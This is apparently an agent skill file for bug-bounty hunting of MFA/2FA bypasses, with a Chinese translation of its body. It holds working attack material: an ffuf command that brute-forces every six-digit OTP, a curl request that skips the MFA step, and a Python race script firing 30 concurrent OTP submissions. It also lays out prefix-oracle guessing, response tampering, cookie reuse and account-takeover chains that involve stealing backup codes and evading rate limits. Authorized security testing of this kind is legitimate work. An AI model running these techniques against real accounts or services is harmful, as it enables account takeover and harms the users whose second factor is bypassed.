---
name: hunt-mfa-bypass
description: "Hunt MFA / 2FA bypass — 7 distinct patterns. (1) MFA not enforced on sensitive endpoints (password change, email change accept without MFA challenge), (2) MFA-step skip via direct navigation to post-login URL, (3) MFA-token replay (same code accepted twice), (4) brute-force the 6-digit OTP without rate limit (10^6 attempts at server speed), (5) race condition on OTP validation, (6) recovery-code dump via /api/me, (7) backup factor downgrade (SMS factor with no rate limit). Plus the chain: cookie theft + password oracle + no step-up = ATO without MFA challenge. Detection: trace auth flow in Burp, find every state transition, check if MFA is middleware-gated vs per-endpoint, check OTP entropy and rate limit on OTP-validate. Validate: attacker session reaching post-MFA state. Use when hunting auth bypass, MFA flows, chaining primitives toward ATO."
sources: hackerone_public, cve_database, nist_800_63b, public_research
report_count: 5
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-mfa-bypass/SKILL.md](../../../../skills/hunt-mfa-bypass/SKILL.md)

## 自主测试优先级

**先尝试工作流绕过，再尝试暴力破解——它们更快，也更有可能成功。**

**模式 1 — 完全跳过 MFA 步骤（最可自动化）：**

1. 使用有效凭据登录 → 获得一个“pre-MFA”会话状态
2. 不完成 MFA，直接访问受保护的资源（`/dashboard`、`/api/me`、`/account/profile`）
3. 如果响应返回用户数据 → MFA 只在 UI 层强制，而非服务端 = Critical

**模式 2 — OTP 重放（重用已消耗的验证码）：**

1. 完成一次有效的 MFA 流程以获得一个可用的 OTP
2. 登出，用相同凭据再次登录
3. 再次提交相同的 OTP
4. 如果被接受 → OTP 使用后未失效

**模式 3 — 提交明显错误的 OTP，观察响应：**
尝试提交 `000000` 或 `123456`。如果响应是 200 或返回会话 token，则 OTP 校验已损坏或仅在客户端进行。

**模式 4 — 部分 / 增量校验（前缀预言机）：**
如果猜测的完整验证码被拒绝，测试服务器是否**逐个前缀**校验 OTP，而非全有或全无。提交一个短的部分验证码并比较响应：

1. 提交 1–3 位的值（例如 `otp=1`，然后 `otp=12`，……）——对于 POST 验证端点，验证码要放在**请求体**中，而不是 URL 查询字符串里，否则服务器读取到的是空值。
2. 如果某个*正确*前缀给出的响应与错误前缀不同（成功/标志位、不同的消息，或不同的长度/耗时间），校验器就会一次一块地泄露正确性。
3. 逐位走完验证码：保留“响应为正确”的前缀，追加 0–9，重复。这把 10^6 次暴力破解压缩到约 10×N 次猜测（6 位验证码 ≤60 次）——在有界测试中非常可行。
   当没有泄露的验证码，也没有跳过/重放路径时，这是首选方法。有些应用会对*任意*正确前缀直接判定成功（所以单个正确的首位数字就能获胜——在放弃之前先遍历 `otp=0,1,…,9`）。
   **关键——保持在同一个会话中：** 重新认证（再次 POST /…/login）会重新生成 OTP，从而丢弃你的前缀进度。整个遍历都要针对同一个已建立的 MFA 会话进行；猜测之间绝不要重新登录。

**关于完整暴力破解：** 在有界测试中暴力尝试全部 10^6 个验证码是不可行的——但上面的前缀预言机（模式 4）通常让这变得不必要。只有在有证据表明没有速率限制且密钥空间较小时，才尝试完整暴力破解。

**证据：** 在未完成 MFA 的情况下，响应中出现会话 token 或受保护资源数据，即可确认绕过。

---

## 19. MFA / 2FA 绕过

> 不断增长的漏洞类别——7 种不同模式。当它能在没有预先会话的情况下实现 ATO 时，报酬为 High/Critical。

### 模式 1：OTP 无速率限制

```bash
# Test with ffuf — all 1M 6-digit codes
ffuf -u "https://target.com/api/verify-otp" \
  -X POST -H "Content-Type: application/json" \
  -H "Cookie: session=YOUR_SESSION" \
  -d '{"otp":"FUZZ"}' \
  -w <(seq -w 000000 999999) \
  -fc 400,429 -t 5
# -t 5 (slow down) — aggressive rates get 429 or ban
```

### 模式 2：OTP 使用后不失效

```
1. Login → receive OTP "123456" → enter it → success
2. Logout → login again with same credentials
3. Try OTP "123456" again
4. If accepted → OTP never invalidated = ATO (attacker sniffs OTP once, reuses forever)
```

### 模式 3：响应篡改

```
1. Enter wrong OTP → capture response in Burp
2. Change {"success":false} → {"success":true} (or 401 → 200)
3. Forward → if app proceeds → client-side only MFA check
```

### 模式 4：跳过 MFA 步骤（工作流绕过）

```bash
# After entering password, app sets a "pre-mfa" cookie → redirects to /mfa
# Test: skip /mfa entirely, access /dashboard directly with pre-mfa cookie
# If app grants access without MFA = auth flow bypass = Critical
curl -s -b "session=PRE_MFA_SESSION" https://target.com/dashboard
```

### 模式 5：MFA 校验上的竞态

```python
import asyncio, aiohttp

async def verify(session, otp):
    async with session.post("https://target.com/api/mfa/verify",
                            json={"otp": otp}) as r:
        return r.status, await r.text()

async def race():
    cookies = {"session": "YOUR_SESSION"}
    async with aiohttp.ClientSession(cookies=cookies) as s:
        # Fire ~30 concurrent submissions of the SAME OTP to hit the TOCTOU
        # window before the server marks it used. Two requests are NOT enough —
        # they almost always resolve sequentially as "already-used" (false negative).
        # Best done as a single-packet / 20+ HTTP-2-stream attack (Turbo Intruder).
        results = await asyncio.gather(*[verify(s, "123456") for _ in range(30)])
        # Race confirmed if >1 success (or 1 success among many "already-used").
        for status, body in results:
            print(status, body)
asyncio.run(race())
```

### 模式 6：备用码暴力破解

```
Backup codes: typically 8 alphanumeric = 36^8 = ~2.8T (too large)
BUT: check if backup codes are only 6-8 digits = 1-10M range = feasible with no rate limit
Also test: can backup codes be reused after exhaustion? Some apps regenerate predictably.
```

### 模式 7：“记住此设备”信任提升

```
1. Complete MFA once on Device A (attacker's browser)
2. Capture the "remember device" cookie
3. Present that cookie from a new IP/browser
4. If MFA skipped = device trust not bound to IP/UA = ATO from any location
```

### MFA 利用链升级

```
Rate limit bypass + no lockout = ATO (Critical)
Response manipulation = client-side only check = Critical
Skip MFA step = auth flow bypass = Critical
OTP reuse = persistent session hijack = High
```

---

## 相关技能与利用链

- **`hunt-ato`** — MFA 绕过是一种原语；ATO 才是最终目标。利用链原语：Cookie 窃取（通过 XSS 或会话固定）+ 密码预言机（登录响应时间/长度差异可在无锁定情况下揭示有效密码）+ 密码更改端点无 MFA 二次验证 = 持久 ATO，且从未面对 OTP 挑战 → 密码被轮换，攻击者把受害者锁在外面。
- **`hunt-race-condition`** — 模式 5（OTP 竞态）属于竞态条件领域；同时加载这两个技能。利用链原语：同一个 6 位 OTP 在服务器标记其已使用之前通过 20 条并行 HTTP/2 流提交（单包 Turbo Intruder 攻击）→ 1 次成功 + 19 次“已使用” → 竞态窗口确认 → 攻击者无需暴力破解，只需猜一次并并行化 → ATO。
- **`hunt-auth-bypass`** — MFA 步骤跳过是工作流层的认证流程绕过。利用链原语：密码步骤后签发 pre-MFA Cookie + 直接导航到 `/dashboard` 跳过 `/mfa` 路由 + 服务器只对 `/mfa` 而非 `/dashboard` 做中间件闸门 = 从仅有密码的状态获得完整认证后访问 → 由于路由闸门位置错误，MFA 从未被强制执行。
- **`hunt-misc`** — 通过 `/api/me` 泄露恢复码属于杂项类信息泄露，串联后会变成 Critical。利用链原语：`/api/me` 返回完整用户对象，包含 `backup_codes` 数组（明文、从不轮换）→ 拥有任意读型 IDOR 或 XSS 的攻击者外带备用码 → 使用其中一个备用码 → MFA 满足 → 无需知道 OTP 即可 ATO。
- **`security-arsenal`** — 当“MFA 已满足”的说法存在于可伪造的 JWT 声明中时，取用 OTP 暴力破解 payload 部分（000000-999999 词表生成器、带 `-t 5 -p 0.5-2` 的 ffuf 速率限制规避模式、通过 proxychains 的分布 IP 轮换）以及 JWT token 重放表。
- **`triage-validation`** — 在对一个仅在攻击者已经拥有密码时才有效的 MFA 绕过来声称 Critical 之前，先运行 Pre-Severity Gate。独立的 MFA 绕过是 High；与密码预言机串联是 Critical；仅与 Cookie 窃取串联是 Critical。利用链问题是区分两者的关键。
